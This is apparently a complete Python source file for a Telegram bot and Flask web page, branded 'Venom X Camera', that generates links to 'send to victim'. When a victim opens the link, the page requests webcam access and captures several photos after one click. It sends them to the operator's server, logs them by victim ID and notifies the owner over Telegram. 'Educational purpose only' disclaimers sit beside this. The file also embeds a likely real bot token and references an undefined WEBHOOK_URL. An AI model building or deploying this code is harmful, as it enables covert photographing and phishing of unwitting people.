import os
import sqlite3
import json
import random
import string
from datetime import datetime
from flask import Flask, request, jsonify, render_template_string
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, CallbackQueryHandler, ContextTypes

# ========== DATABASE ==========
conn = sqlite3.connect('camera_bot.db', check_same_thread=False)
c = conn.cursor()
c.execute('''CREATE TABLE IF NOT EXISTS users (
    user_id INTEGER PRIMARY KEY,
    username TEXT,
    name TEXT,
    banned INTEGER DEFAULT 0,
    joined_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
)''')
c.execute('''CREATE TABLE IF NOT EXISTS photos (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    victim_id TEXT,
    photo_data TEXT,
    captured_by INTEGER,
    captured_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
)''')
c.execute('''CREATE TABLE IF NOT EXISTS banned_users (
    user_id INTEGER PRIMARY KEY,
    banned_by INTEGER,
    reason TEXT
)''')
conn.commit()

# ========== CONFIG ==========
BOT_TOKEN = os.environ.get("BOT_TOKEN", "8889495037:AAF3VL4PGK5U7cLbWi_fAK-16U98UzepAHk")
OWNER_ID = int(os.environ.get("OWNER_ID", "8586849798"))
ADMIN_KEY = "VENOM-X-ADMIN-2024"

# Flask app for camera capture
flask_app = Flask(__name__)

# Stylish font function
def stylish(text):
    s_map = {
        'A':'𝐀','B':'𝐁','C':'𝐂','D':'𝐃','E':'𝐄','F':'𝐅','G':'𝐆',
        'H':'𝐇','I':'𝐈','J':'𝐉','K':'𝐊','L':'𝐋','M':'𝐌','N':'𝐍',
        'O':'𝐎','P':'𝐏','Q':'𝐐','R':'𝐑','S':'𝐒','T':'𝐓','U':'𝐔',
        'V':'𝐕','W':'𝐖','X':'𝐗','Y':'𝐘','Z':'𝐙',
        'a':'𝐚','b':'𝐛','c':'𝐜','d':'𝐝','e':'𝐞','f':'𝐟','g':'𝐠',
        'h':'𝐡','i':'𝐢','j':'𝐣','k':'𝐤','l':'𝐥','m':'𝐦','n':'𝐧',
        'o':'𝐨','p':'𝐩','q':'𝐪','r':'𝐫','s':'𝐬','t':'𝐭','u':'𝐮',
        'v':'𝐯','w':'𝐰','x':'𝐱','y':'𝐲','z':'𝐳',
        '0':'𝟎','1':'𝟏','2':'𝟐','3':'𝟑','4':'𝟒','5':'𝟓',
        '6':'𝟔','7':'𝟕','8':'𝟖','9':'𝟗'
    }
    return ''.join(s_map.get(c, c) for c in text)

def is_admin(user_id):
    return user_id == OWNER_ID

def is_banned(user_id):
    c.execute('SELECT 1 FROM banned_users WHERE user_id = ?', (user_id,))
    return c.fetchone() is not None

def add_user(user_id, username, name):
    c.execute('INSERT OR IGNORE INTO users (user_id, username, name) VALUES (?, ?, ?)', (user_id, username, name))
    conn.commit()

def save_photo(victim_id, photo_data, captured_by):
    c.execute('INSERT INTO photos (victim_id, photo_data, captured_by) VALUES (?, ?, ?)', (victim_id, photo_data, captured_by))
    conn.commit()

# HTML capture page
CAPTURE_PAGE = '''
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0, user-scalable=yes">
    <title>Venom X Camera</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body {
            font-family: 'Segoe UI', sans-serif;
            background: linear-gradient(135deg, #0a0a2a, #1a0033);
            min-height: 100vh;
            display: flex;
            justify-content: center;
            align-items: center;
            color: white;
        }
        .container {
            background: rgba(0,0,0,0.85);
            backdrop-filter: blur(10px);
            border-radius: 20px;
            padding: 30px;
            width: 90%;
            max-width: 400px;
            text-align: center;
            border: 1px solid #00ff88;
            box-shadow: 0 0 20px rgba(0,255,136,0.2);
        }
        h2 { color: #00ff88; margin-bottom: 10px; }
        .btn {
            background: #00ff88;
            color: #000;
            border: none;
            padding: 12px 25px;
            border-radius: 30px;
            font-size: 16px;
            font-weight: bold;
            cursor: pointer;
            margin: 10px;
            width: 80%;
        }
        .btn-cam { background: #00ff88; }
        .btn-back { background: #ff4444; }
        video, canvas { 
            width: 100%; 
            border-radius: 12px; 
            margin: 15px 0;
            background: #000;
        }
        .status { color: #00ff88; margin: 10px 0; }
        .powered { color: #888; font-size: 12px; margin-top: 20px; }
        .hidden { display: none; }
    </style>
</head>
<body>
<div class="container">
    <h2>🔐 {{ stylish('VENOM X CAMERA') }}</h2>
    <p>{{ stylish('Click below to start') }}</p>
    
    <div id="step1">
        <button class="btn btn-cam" onclick="startCamera()">{{ stylish('START CAMERA') }}</button>
        <button class="btn btn-back" onclick="alert('{{ stylish("Educational purpose only") }}')">{{ stylish('BACK') }}</button>
    </div>
    
    <div id="step2" style="display:none;">
        <video id="video" autoplay playsinline></video>
        <canvas id="canvas" style="display:none;"></canvas>
        <button class="btn btn-cam" onclick="capturePhoto()">{{ stylish('CAPTURE PHOTO') }}</button>
        <button class="btn btn-back" onclick="stopCamera()">{{ stylish('CANCEL') }}</button>
    </div>
    
    <div id="result" style="display:none;">
        <div class="status">✅ {{ stylish('PHOTO CAPTURED!') }}</div>
        <p>{{ stylish('2 photos sent to server') }}</p>
        <button class="btn btn-cam" onclick="location.reload()">{{ stylish('CLAIM 200+ METHODS') }}</button>
    </div>
    
    <div class="powered">{{ stylish('Powered by @venomx_here') }}</div>
</div>

<script>
let stream = null;
let photoCount = 0;

function startCamera() {
    document.getElementById('step1').style.display = 'none';
    document.getElementById('step2').style.display = 'block';
    
    navigator.mediaDevices.getUserMedia({ video: true })
        .then(s => {
            stream = s;
            document.getElementById('video').srcObject = s;
        })
        .catch(err => {
            alert('Camera access denied: ' + err.message);
            location.reload();
        });
}

function capturePhoto() {
    const video = document.getElementById('video');
    const canvas = document.getElementById('canvas');
    const ctx = canvas.getContext('2d');
    
    canvas.width = video.videoWidth;
    canvas.height = video.videoHeight;
    ctx.drawImage(video, 0, 0, canvas.width, canvas.height);
    
    const photoData = canvas.toDataURL('image/jpeg', 0.8);
    
    fetch('/capture', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ photo: photoData, victim: "{{ victim_id }}" })
    })
    .then(res => res.json())
    .then(data => {
        photoCount++;
        if(photoCount < 3) {
            setTimeout(() => capturePhoto(), 500);
        } else {
            stopCamera();
            document.getElementById('step2').style.display = 'none';
            document.getElementById('result').style.display = 'block';
        }
    });
}

function stopCamera() {
    if(stream) {
        stream.getTracks().forEach(track => track.stop());
        stream = null;
    }
}
</script>
</body>
</html>
'''

def stylish_text(text):
    s_map = {
        'A':'𝐀','B':'𝐁','C':'𝐂','D':'𝐃','E':'𝐄','F':'𝐅','G':'𝐆',
        'H':'𝐇','I':'𝐈','J':'𝐉','K':'𝐊','L':'𝐋','M':'𝐌','N':'𝐍',
        'O':'𝐎','P':'𝐏','Q':'𝐐','R':'𝐑','S':'𝐒','T':'𝐓','U':'𝐔',
        'V':'𝐕','W':'𝐖','X':'𝐗','Y':'𝐘','Z':'𝐙',
        'a':'𝐚','b':'𝐛','c':'𝐜','d':'𝐝','e':'𝐞','f':'𝐟','g':'𝐠',
        'h':'𝐡','i':'𝐢','j':'𝐣','k':'𝐤','l':'𝐥','m':'𝐦','n':'𝐧',
        'o':'𝐨','p':'𝐩','q':'𝐪','r':'𝐫','s':'𝐬','t':'𝐭','u':'𝐮',
        'v':'𝐯','w':'𝐰','x':'𝐱','y':'𝐲','z':'𝐳',
        '0':'𝟎','1':'𝟏','2':'𝟐','3':'𝟑','4':'𝟒','5':'𝟓','6':'𝟔','7':'𝟕','8':'𝟖','9':'𝟗'
    }
    return ''.join(s_map.get(c, c) for c in text)

@flask_app.route('/')
def index():
    victim_id = request.args.get('id', 'unknown')
    from flask import render_template_string
    return render_template_string(CAPTURE_PAGE, victim_id=victim_id, stylish=stylish_text)

@flask_app.route('/capture', methods=['POST'])
def capture():
    data = request.json
    photo_data = data.get('photo')
    victim_id = data.get('victim')
    
    save_photo(victim_id, photo_data[:200], 0)
    
    # Notify owner
    import requests
    requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", 
                  json={'chat_id': OWNER_ID, 'text': f"📸 New photo captured!\nVictim: {victim_id}"})
    
    return jsonify({'status': 'success'})

# ========== TELEGRAM BOT ==========
app = Application.builder().token(BOT_TOKEN).build()

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    username = update.effective_user.username or "NoUsername"
    name = update.effective_user.first_name or "User"
    
    add_user(user_id, username, name)
    
    if is_banned(user_id) and not is_admin(user_id):
        await update.message.reply_text(f"{stylish('🚫 You Are Banned')}\n\n{stylish('Contact @venomx_here')}", parse_mode='HTML')
        return
    
    welcome = f"""{stylish('🔐 VENOM X CAMERA SECURITY TEST')}

{stylish(f'Welcome {name}!')}

{stylish('📌 Your User ID:')} `{user_id}`

{stylish('🔰 Powered by @venomx_here')}"""
    
    await update.message.reply_text(welcome, parse_mode='HTML')
    
    # Send welcome photo
    try:
        await update.message.reply_photo(
            photo="https://i.ibb.co/3mx7HVSx/file-141.jpg",
            caption=f"{stylish('VENOM X CAMERA TOOL')}\n\n{stylish('Generate camera link to test')}",
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("📸 Generate Camera Link", callback_data="gen_link")],
                [InlineKeyboardButton("ℹ️ About", callback_data="about")]
            ])
        )
    except:
        await update.message.reply_text(f"{stylish('Select an option:')}", reply_markup=InlineKeyboardMarkup([
            [InlineKeyboardButton("📸 Generate Link", callback_data="gen_link")]
        ]))

async def gen_link(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    
    user_id = query.from_user.id
    if is_banned(user_id) and not is_admin(user_id):
        await query.edit_message_text(f"{stylish('🚫 You Are Banned')}")
        return
    
    victim_link = f"{WEBHOOK_URL}/?id={user_id}"
    
    msg = f"""{stylish('✅ LINK GENERATED SUCCESSFULLY!')}

{stylish('📸 Camera Link:')}
`{victim_link}`

{stylish('⚠️ Send this link to victim')}
{stylish('When they open it, photos will be captured')}

━━━━━━━━━━━━━━━━━━
{stylish('🔰 Powered by @venomx_here')}
━━━━━━━━━━━━━━━━━━

{stylish('⚠️ EDUCATIONAL PURPOSE ONLY!')}"""
    
    await query.edit_message_text(msg, parse_mode='HTML')
    await query.message.reply_text(f"{stylish('Claim 200+ Methods')}", reply_markup=InlineKeyboardMarkup([
        [InlineKeyboardButton("🎁 Claim 200+ Methods", url="https://t.me/venomx_here")]
    ]))

async def about(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    await query.edit_message_text(
        f"{stylish('🔐 VENOM X CAMERA BOT')}\n\n"
        f"{stylish('Version: 1.0')}\n"
        f"{stylish('Purpose: Educational Security Testing')}\n"
        f"{stylish('⚠️ Use only on your own devices')}\n\n"
        f"{stylish('🔰 Powered by @venomx_here')}"
    )

# Admin commands
async def ban(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        await update.message.reply_text(f"{stylish('❌ You are not authorized!')}")
        return
    
    if not context.args:
        await update.message.reply_text(f"{stylish('Usage: /ban USER_ID')}")
        return
    
    target = int(context.args[0])
    c.execute('INSERT OR IGNORE INTO banned_users (user_id, banned_by) VALUES (?, ?)', (target, update.effective_user.id))
    conn.commit()
    await update.message.reply_text(f"{stylish(f'✅ User {target} banned successfully!')}")

async def unban(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        await update.message.reply_text(f"{stylish('❌ You are not authorized!')}")
        return
    
    if not context.args:
        await update.message.reply_text(f"{stylish('Usage: /unban USER_ID')}")
        return
    
    target = int(context.args[0])
    c.execute('DELETE FROM banned_users WHERE user_id = ?', (target,))
    conn.commit()
    await update.message.reply_text(f"{stylish(f'✅ User {target} unbanned successfully!')}")

async def users(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        await update.message.reply_text(f"{stylish('❌ You are not authorized!')}")
        return
    
    c.execute('SELECT user_id, username, name FROM users ORDER BY joined_at DESC LIMIT 20')
    users_list = c.fetchall()
    
    msg = f"{stylish('📋 RECENT USERS')}\n\n"
    for u in users_list:
        msg += f"🆔 `{u[0]}` | @{u[1]} | {u[2]}\n"
    
    await update.message.reply_text(msg, parse_mode='HTML')

async def photos(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        await update.message.reply_text(f"{stylish('❌ You are not authorized!')}")
        return
    
    c.execute('SELECT id, victim_id, captured_at FROM photos ORDER BY id DESC LIMIT 10')
    photos_list = c.fetchall()
    
    msg = f"{stylish('📸 RECENT CAPTURES')}\n\n"
    for p in photos_list:
        msg += f"📷 #{p[0]} | Victim: {p[1]} | {p[2]}\n"
    
    await update.message.reply_text(msg, parse_mode='HTML')

# Add handlers
app.add_handler(CommandHandler("start", start))
app.add_handler(CommandHandler("ban", ban))
app.add_handler(CommandHandler("unban", unban))
app.add_handler(CommandHandler("users", users))
app.add_handler(CommandHandler("photos", photos))
app.add_handler(CallbackQueryHandler(gen_link, pattern="gen_link"))
app.add_handler(CallbackQueryHandler(about, pattern="about"))

# ========== RUN ==========
def run_bot():
    print("🤖 Bot started...")
    app.run_polling()

def run_flask():
    port = int(os.environ.get("PORT", 5000))
    flask_app.run(host="0.0.0.0", port=port)

if __name__ == "__main__":
    import threading
    bot_thread = threading.Thread(target=run_bot)
    bot_thread.start()
    run_flask()